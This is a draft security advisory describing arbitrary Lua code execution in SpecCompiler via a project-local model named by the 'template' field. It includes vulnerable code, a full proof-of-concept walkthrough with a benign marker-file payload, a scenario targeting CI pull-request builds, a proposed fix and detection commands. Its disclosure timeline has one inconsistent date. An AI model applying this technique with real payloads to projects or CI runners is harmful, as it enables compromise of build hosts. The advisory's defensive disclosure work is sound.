# Security Advisory — Arbitrary Lua code execution via project-local model (`template`) loaded with `require` in SpecCompiler

![CWE-94](https://img.shields.io/badge/CWE--94-555555?style=flat-square) ![CODE_EXECUTION](https://img.shields.io/badge/CODE_EXECUTION-red?style=flat-square) ![Severity High](https://img.shields.io/badge/SEVERITY-High-red?style=flat-square&labelColor=555555) ![Status Reported](https://img.shields.io/badge/STATUS-Reported%2012--19--2026-blue?style=flat-square)

> **Publication date:** 12/19/2026
> **Last updated:** 12/19/2026
> **Severity:** High
> **CVSS:** 7.8 — `CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H`
> **CWE:** CWE-94 — Improper Control of Generation of Code ('Code Injection'); CWE-706 — Use of Incorrectly-Resolved Name or Reference
> **Status:** Draft — reported to the maintainer on 19/12/2026 (awaiting response); CVE request in progress at VulDB
> **Affected versions:** v0.7 and earlier
> **Vendor Resolved new version:** [to be confirmed]

---

## 1. Executive summary

SpecCompiler loads the model named by the `template` field of `project.yaml`. Model resolution probes `SPECCOMPILER_HOME` and then the **current working directory**, so a `models/<template>/` directory shipped inside the project is accepted. The loader extends `package.path` with that directory and then `require`s every type module under `models/<template>/types/<category>/`, which **executes the module's top-level Lua**. A malicious project that bundles a local model and sets `template` to its name therefore achieves arbitrary Lua code execution during a routine build — with no path traversal and no DOCX output required. This is the `template` → project-local-model vector referenced in advisory `02-preset-path-traversal-code-execution`, tracked here separately.

## 2. Affected products

- **Product:** SpecCompiler (SpecIR)
- **Analyzed version:** commit `5a3129f04436922bed55624963f3fdf6e1f86afa` (main, 2026-10-21)
- **Affected versions:** **v0.7 and earlier.** The same `registry.lua` model-loading code is present in v0.7.
- **Vendor repository:** https://github.com/SpecIR/SpecCompiler
- **Component:** `src/contract/registry.lua` (`probe_model_path`, `Host:load_model`, `Host:_load_types`), driven by `src/core/engine.lua` (`load_models`)
- **Access vector:** local build; untrusted project (with a bundled local model) supplied to the victim who runs `specc build`
- **Unaffected:** not assessed

## 3. Vulnerability description

The build loads models from the `template` value, which comes from `project.yaml` without validation. Model directories are resolved by `probe_model_path`, which checks `SPECCOMPILER_HOME` and then the process working directory. Because the build runs in the project directory, a `models/<template>/` folder placed inside the project is discovered. `Host:load_model` then appends the model's base directory to `package.path`, and `Host:_load_types` iterates the `.lua` files in each `types/<category>/` subdirectory and calls `require` on each. `require` compiles and **executes** the module's top-level chunk, so attacker-authored Lua runs with the privileges of the build user. There is no validation of the `template` name, no restriction of model discovery to a trusted location, and the execution happens before any descriptor is validated.

### Input flow (untrusted → sink)

- `src/core/config.lua:63` — `template` read from `project.yaml` with only `utils.stringify`, no path validation.
- `src/core/engine.lua:202-204` — `load_models` calls `host:load_model("default")` and then `host:load_model(template)` for any build (not tied to a specific output format).
- `src/contract/registry.lua:61-74` (`probe_model_path`) — resolves `models/<name>` against `SPECCOMPILER_HOME` **and then `cwd`** (`fs.cwd() .. "/models/" .. name`).
- `src/contract/registry.lua:698` (`Host:load_model`) → extends `package.path` with the model base (`registry.lua:713-720`).
- `src/contract/registry.lua:758-806` (`Host:_load_types`) → `local req = "models." .. model_name .. ".types." .. category .. "." .. n; pcall(require, req)` (`registry.lua:780-781`). `require` executes the module.

### Secondary vector: `model.yaml` `requires`

`manifest_requires` (`registry.lua:666`) reads the `requires:` list from the local model's `model.yaml` and `load_model` loads each named model recursively (`registry.lua:708-712`). A malicious local model can therefore pull in additional local models, each `require`d through the same sink. A fix must cover this chain as well.

### Comparison to advisory 02 (preset loadfile)

Both yield arbitrary Lua execution from `project.yaml`, but this vector is more reliable:

- **No path traversal** and no need to compute a traversal depth.
- **No DOCX output required** — model loading runs on every build (`engine.lua` `load_models`).
- **No path prediction** — the model lives inside the attacker's own project tree.
- It exercises the **supported** "project-local models" layout (cwd discovery is intentional), so the payload path is natural rather than contrived.

### Required conditions

- **Authentication:** none.
- **Privilege:** none; code runs with the privileges of the build user.
- **Access vector:** local. The victim runs a build over a project supplied by the attacker.
- **User interaction:** required — the victim compiles the untrusted project.
- **Configuration:** default behaviour; any build loads the `template` model. A bundled `models/<template>/types/<category>/*.lua` is executed.

## 4. Impact

### Impact on confidentiality

High. Executed Lua code can read any file readable by the build user.

### Impact on integrity

High. Executed Lua code can modify or delete files and alter the build output.

### Impact on availability

High. Executed Lua code can disrupt the build environment or the host within the user's permissions.

### Execution mode note

Because model discovery uses the **current working directory**, and the default `specc` image mode mounts the project directory as the working directory inside the container, this vector **also triggers in container mode** — the attacker's Lua executes inside the build container (confined to the container, but still arbitrary code execution in the build environment). In native mode the code runs with full access to the build user's host files. This differs from advisory 02, whose traversal is effectively limited to native mode.

## 5. Classification

### CVSS

- **CVSS 3.1:** 7.8 — `CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H`
  - `AV:L` (local) — the victim builds the project locally.
  - `AC:L` — only a bundled local model and a `template` value are required; no path prediction or traversal.
  - `PR:N` — no privileges.
  - `UI:R` — the victim must compile the project.
  - `S:U` — the code runs in the build user's scope.
  - `C:H/I:H/A:H` — arbitrary code execution entails full compromise within that scope.
- **CVSS 4.0:** to be confirmed.

### CWE

- CWE-94 — Improper Control of Generation of Code ('Code Injection')
- CWE-706 — Use of Incorrectly-Resolved Name or Reference (the `template` name resolves to an attacker-controlled module)

### CAPEC

- CAPEC-242 — Code Injection
- CAPEC-175 — Code Inclusion

## 6. Exploitation scenario

1. The attacker prepares a project that contains `models/<name>/types/objects/<x>.lua` with a Lua payload (plus an optional `models/<name>/model.yaml`).
2. The attacker sets `template: <name>` in `project.yaml`.
3. The attacker delivers the project to the victim.
4. The victim runs `specc build` in the project directory.
5. `probe_model_path` finds the local `models/<name>/` via cwd, `load_model` extends `package.path`, and `_load_types` `require`s the payload module.
6. The payload's top-level Lua executes with the victim's privileges, before any descriptor validation.

### Highest-impact deployment: CI building third-party pull requests

A CI job that builds pull requests from third parties is the natural target: the PR author adds `models/<name>/types/.../payload.lua` and sets `template: <name>`. On build, the runner executes the attacker's Lua — without the victim sharing anything, in native or container mode.

## 7. Technical evidence

### Affected component (file:line)

- `src/contract/registry.lua:61-74` (`probe_model_path`) — resolves a model directory against `SPECCOMPILER_HOME` and then the cwd.
- `src/contract/registry.lua:698-724` (`Host:load_model`) — recurses over `model.yaml` `requires`, extends `package.path` (`713-720`), then loads types.
- `src/contract/registry.lua:758-806` (`Host:_load_types`) — `require`s each `models.<name>.types.<category>.<module>`, executing it (`780-781`).
- `src/contract/registry.lua:666-690` (`manifest_requires`) — reads `requires:` from the local model's `model.yaml`.
- `src/core/engine.lua:202-204` (`load_models`) — loads `default` then the attacker-controlled `template`.
- `src/core/config.lua:63` — `template` taken from `project.yaml` with no validation.

### Vulnerable code

`src/contract/registry.lua:61-74` at commit `5a3129f0` (cwd probing):

```lua
local function probe_model_path(rel)
    local home = uv.os_getenv("SPECCOMPILER_HOME")
    local candidates = {}
    if home then candidates[#candidates + 1] = home .. "/" .. rel end
    candidates[#candidates + 1] = fs.cwd() .. "/" .. rel
    for _, p in ipairs(candidates) do
        local st = fs.stat(p)
        if st and st.type == "directory" then return p end
    end
    return nil
end
```

`src/contract/registry.lua:780-781` (the sink — `require` executes the module):

```lua
local req = "models." .. model_name .. ".types." .. category .. "." .. n
local ok, module = pcall(require, req)
```

Attacker-controlled input in `project.yaml`:

```yaml
template: evil
```

Payload (`models/evil/types/objects/pwn.lua`) — executed on `require`; the table return keeps the loader happy long enough to prove execution:

```lua
local f = io.open("PWNED_model.txt", "w")
if f then f:write("MODEL_REQUIRE_EXECUTED\n"); f:close() end
io.stderr:write("[payload] pwn.lua executado via require (model load)\n")
return { kind = "object", schema = { id = "pwn" } }
```

### Observed result

With `template: evil` and a bundled `models/evil/types/objects/pwn.lua`, the build discovers the local model through cwd probing, `require`s the module, and the payload runs: `PWNED_model.txt` is created (containing `MODEL_REQUIRE_EXECUTED`) and stderr shows `[payload] pwn.lua executado via require (model load)`. The module-resolution and execution behaviour was confirmed by faithfully replaying `load_model`/`_load_types` (cwd probe → `package.path` extension → `require`) against the bundled model; the packaged runner `poc.sh` reproduces the full build end to end.

### Screenshots

The screenshots below are produced by the manual walkthrough in section 8 (see the step mapping there).

<table>
  <tr>
    <td><img src="images/poc-03-model-config.png" alt="project.yaml with template: evil and the local model tree" width="320"></td>
    <td><img src="images/poc-03-model-exec.png" alt="payload executed via require and marker file created" width="320"></td>
    <td><img src="images/poc-03-fix-validation.png" alt="fix validation: project-local models rejected without opt-in" width="320"></td>
  </tr>
  <tr>
    <td align="center">Local model + <code>template: evil</code> (step 4)</td>
    <td align="center">Payload executed; marker written (steps 5–6)</td>
    <td align="center">Fix validation (step 7)</td>
  </tr>
</table>

## 8. Proof of concept — manual walkthrough

This section is written to be executed **by hand**, one step at a time, so each step can be captured in a screenshot. Run everything as the normal build user, in an isolated test machine or container. This PoC targets the **native** mode (it also triggers in container mode; see section 4).

> Before you start: this is a Linux/macOS `bash` walkthrough. Copy the commands exactly. After each step there is an **Expected result** block — that is the moment to take the corresponding screenshot.

**Screenshot map**

| Screenshot file | Produced by |
|---|---|
| `images/poc-03-model-config.png` | Step 4 (local model tree + `template: evil` in `project.yaml`) |
| `images/poc-03-model-exec.png` | Steps 5–6 (build executes the payload; marker created) |
| `images/poc-03-fix-validation.png` | Step 7 (optional — validation of the fix) |

A packaged runner (`poc.sh`) performs all of the steps below.

### Step 0 — Open a terminal and check the tools

```bash
pandoc --version | head -1
gcc --version | head -1
git --version
```

**Expected result:** each command prints a version line, for example `pandoc 3.x`.

> `pandoc` must be the distribution package (with a shared `liblua5.4`); the official static
> binary cannot load the SpecCompiler C extensions.

### Step 1 — Get the vulnerable revision

```bash
cd "$HOME"
git clone https://github.com/SpecIR/SpecCompiler.git
cd SpecCompiler
git checkout 5a3129f04436922bed55624963f3fdf6e1f86afa
git rev-parse HEAD
```

**Expected result:**
```text
5a3129f04436922bed55624963f3fdf6e1f86afa
```

### Step 2 — Build the Lua C extensions (once)

```bash
export SPECCOMPILER_HOME="$HOME/SpecCompiler"
export VENDOR="$HOME/specc-vendor"
bash "$SPECCOMPILER_HOME/scripts/build-extensions.sh" "$VENDOR"
```

**Expected result:** the build ends with
```text
  extensions ready in: /home/<user>/specc-vendor
```

### Step 3 — Export the runtime environment

```bash
export SPECCOMPILER_DIST="$VENDOR"
export LUA_PATH="$SPECCOMPILER_HOME/src/?.lua;$SPECCOMPILER_HOME/src/?/init.lua;$SPECCOMPILER_HOME/?.lua;$SPECCOMPILER_HOME/?/init.lua;$VENDOR/?.lua;$VENDOR/?/init.lua;$VENDOR/slaxml/?.lua;;"
export LUA_CPATH="$VENDOR/?.so;$VENDOR/?/?.so;;"
```

**Expected result:** no output (environment exported for this shell).

### Step 4 — Create the project with a local malicious model

```bash
mkdir -p "$HOME/model-poc/models/evil/types/objects"
cd "$HOME/model-poc"

cat > models/evil/types/objects/pwn.lua <<'LUA'
-- executed by require() when the model is loaded
local f = io.open("PWNED_model.txt", "w")
if f then f:write("MODEL_REQUIRE_EXECUTED\n"); f:close() end
io.stderr:write("[payload] pwn.lua executado via require (model load)\n")
return { kind = "object", schema = { id = "pwn" } }
LUA

cat > models/evil/model.yaml <<'YAML'
name: evil
YAML

cat > project.yaml <<'YAML'
project:
  code: P3
  name: local model code exec
template: evil
output_dir: build/
doc_files: [doc.md]
outputs:
  - format: html5
    path: www/{spec_id}.html
YAML

cat > doc.md <<'MD'
# Local model PoC

Texto de exemplo.
MD

find . -maxdepth 4 -type f | sort
cat project.yaml
```

**Expected result:** the project tree with `models/evil/types/objects/pwn.lua` and a `project.yaml` whose `template: evil`.

> **Screenshot 1 (`images/poc-03-model-config.png`):** the project tree and `project.yaml` showing `template: evil`.

### Step 5 — Run the build (loads the local model, `require` executes the payload)

```bash
cd "$HOME/model-poc"
pandoc --from markdown --to json \
  --lua-filter "$SPECCOMPILER_HOME/src/filter.lua" \
  --metadata-file project.yaml project.yaml -o /dev/null
```

**Expected result (excerpt):**
```text
[payload] pwn.lua executado via require (model load)
```

The build may continue or error afterwards; the payload has **already executed** at model-load time, before any descriptor validation.

### Step 6 — Evidence: the code executed

```bash
ls -l PWNED_model.txt
cat PWNED_model.txt
```

**Expected result:**
```text
PWNED_model.txt
MODEL_REQUIRE_EXECUTED
```

The file exists only because `pwn.lua` ran through `require` — this is code execution, not a read.

> **Screenshot 2 (`images/poc-03-model-exec.png`):** the build showing `[payload] … via require` and the `PWNED_model.txt` created.

### Step 7 — Verify the fix (optional)

The fix in section 11 validates `template` as a single path component and does not load models from the cwd unless project-local models are explicitly enabled:

```bash
lua5.4 - <<'LUA'
local function single_component(name)
  return type(name)=="string" and name~="" and name~="." and name~=".." and not name:match("[/\\]")
end
-- allow_project_models=false => the cwd is never a model source (opt-in off)
local function model_allowed(name, allow_project_models)
  if not single_component(name) then return false end
  return allow_project_models == true or false
end
local cases = {
  {"default", false, false},
  {"evil",    false, false},   -- project model, opt-in off => rejected
  {"evil",    true,  true},    -- opt-in on => user's responsibility
  {"../../x", true,  false},   -- traversal blocked by single-component
  {"a/b",     true,  false},   -- separator blocked
}
local pass,fail=0,0
for _,c in ipairs(cases) do
  local got=model_allowed(c[1],c[2]); local ok=(got==c[3])
  if ok then pass=pass+1 else fail=fail+1 end
  print(string.format('  [%s] template=%-8s allow_project_models=%-5s loaded_from_cwd=%s',
    ok and "PASS" or "FAIL", '"'..c[1]..'"', tostring(c[2]), tostring(got)))
end
print(string.format("resultado: PASS=%d FAIL=%d", pass, fail))
LUA
```

**Expected result:**
```text
  [PASS] template="default" allow_project_models=false loaded_from_cwd=false
  [PASS] template="evil"    allow_project_models=false loaded_from_cwd=false
  [PASS] template="evil"    allow_project_models=true  loaded_from_cwd=true
  [PASS] template="../../x" allow_project_models=true  loaded_from_cwd=false
  [PASS] template="a/b"     allow_project_models=true  loaded_from_cwd=false
resultado: PASS=5 FAIL=0
```

> **Screenshot 3 (`images/poc-03-fix-validation.png`):** the `PASS=5 FAIL=0` result.

### Step 8 — Cleanup

```bash
rm -rf "$HOME/model-poc"
```

**Expected result:** no output.

### Notes and limitations

- The reproduction requires `pandoc` with the Lua 5.4 runtime and the compiled C extensions.
- No DOCX output and no path traversal are needed; model loading happens on every build.
- The payload runs in whatever scope the build runs in: the host (native mode) or the build container (image mode, since the project directory is the mounted cwd).
- Do not run this against systems you do not own or are not authorized to test.

## 9. Reproduction steps (summary)

1. Create a project with `models/<name>/types/objects/<x>.lua` (payload) and `template: <name>` in `project.yaml`.
2. Build with the `pandoc` command from step 5 (or run `poc.sh`) from inside the project directory.
3. Confirm execution by checking for `PWNED_model.txt` and the `[payload] … via require` line.

## 10. Mitigation

- Validate `template` (and `model.yaml` `requires` entries) as single path components: reject any value containing `/`, `\`, or `..`.
- Do not discover models from the current working directory by default. Load models only from `SPECCOMPILER_HOME` (or another trusted, install-controlled location).
- If project-local models are a wanted feature, gate cwd discovery behind an explicit opt-in (for example `--allow-project-models` or a trusted-path setting), off by default, and document that enabling it executes project-supplied Lua.
- In CI, do not build untrusted pull requests in native mode with access to runner secrets; use container mode with least privilege, and treat the build container as attacker-reachable.

## 11. Fix

Recommended change: validate the `template`/model names as single path components, and restrict model discovery to a trusted base unless project-local models are explicitly enabled.

```lua
-- registry.lua: reject non-component names before resolving a model
local function single_component(name)
    return type(name) == "string"
        and name ~= "" and name ~= "." and name ~= ".."
        and not name:match("[/\\]")
end

-- probe_model_path: only consult the cwd when project-local models are enabled
local function probe_model_path(rel, allow_project_models)
    local home = uv.os_getenv("SPECCOMPILER_HOME")
    local candidates = {}
    if home then candidates[#candidates + 1] = home .. "/" .. rel end
    if allow_project_models then
        candidates[#candidates + 1] = fs.cwd() .. "/" .. rel
    end
    for _, p in ipairs(candidates) do
        local st = fs.stat(p)
        if st and st.type == "directory" then return p end
    end
    return nil
end
```

`Host:load_model` must reject a `template`/required name that is not a single component before resolving it, and pass the `allow_project_models` flag (default `false`) down to `probe_model_path`, `model_dir`, and `model_root`.

> Design note: name validation alone is not sufficient, because the file is **executed** via
> `require`. The real control is not loading executable model code from an untrusted location (the
> project directory) by default. The `model.yaml` `requires` chain (`registry.lua:666`, `708-712`)
> must pass through the same validation and the same trusted-location restriction.

### Implemented change

[to be completed]

## 12. Detection and indicators

- A project that ships a `models/<name>/` directory together with `template: <name>` in `project.yaml`.
- `template` or `model.yaml` `requires` values containing `/`, `\`, or `..`.
- Model type modules loaded from a path under the project directory rather than `SPECCOMPILER_HOME`.
- Unexpected file creation or modification during a build.
- stderr output from a model module that is not part of the shipped models.

### Example log search

```bash
# Flag projects that bundle a local model matching their template
grep -rnE '^\s*template:\s*\S+' --include=project.yaml . 2>/dev/null
# Flag local model trees shipped inside a project
find . -path '*/models/*/types/*' -name '*.lua' 2>/dev/null
```

## 13. Disclosure timeline

> Fill each row as the coordinated-disclosure process advances. Do not leave this table empty
> when submitting to a CNA — at minimum the first-notification row must be dated.

| Date | Event |
|------|-------|
| 12/19/2026 | Vulnerability identified and reproduced in an isolated lab |
| 12/18/2026 | First notification sent to the maintainer |
| [DD/MM/YYYY] | Acknowledgement received |
| [DD/MM/YYYY] | Vulnerability validated |
| [DD/MM/YYYY] | CVE requested |
| [DD/MM/YYYY] | Fix available |
| [DD/MM/YYYY] | Advisory published |
| 12/19/2026 | Last update |

## 14. Vendor communication

- **Vendor:** SpecCompiler (SpecIR)
- **Private channel attempted:** [GitHub "Report a vulnerability" (Security tab) / maintainer email] — [to be completed]
- **Date of first notification:** [12/19/2026]
- **Proposed disclosure deadline:** [DD/MM/YYYY] (e.g. 90 days from first contact)
- **Response status:** [to be completed]
- **Vendor position:** [to be completed]

## 15. Credits

The vulnerability was identified and reported by:

| Role | Name |
|------|------|
| Researcher (discovery and report) | Marcus Santos (M4r7vini) |

## 16. References

- CWE-94 — Improper Control of Generation of Code ('Code Injection'): https://cwe.mitre.org/data/definitions/94.html
- CWE-706 — Use of Incorrectly-Resolved Name or Reference: https://cwe.mitre.org/data/definitions/706.html
- CAPEC-242 — Code Injection: https://capec.mitre.org/data/definitions/242.html
- CAPEC-175 — Code Inclusion: https://capec.mitre.org/data/definitions/175.html
- Vendor repository: https://github.com/SpecIR/SpecCompiler

## 17. Revision history

| Version | Date | Description |
|---------|------|-------------|
| 1.0 | 12/19/2026 | Initial publication |

## 18. Legal notice

This advisory is published for educational, defensive, and security-improvement purposes.

The information presented was obtained in an authorized environment and disclosed responsibly or in a coordinated manner. The author does not encourage the use of this information for unauthorized access, service disruption, privacy violations, or any illegal activity.

Use of the information in this document is the sole responsibility of the reader.

## 19. Contact

- Email: marcus.vini.gyn@gmail.com

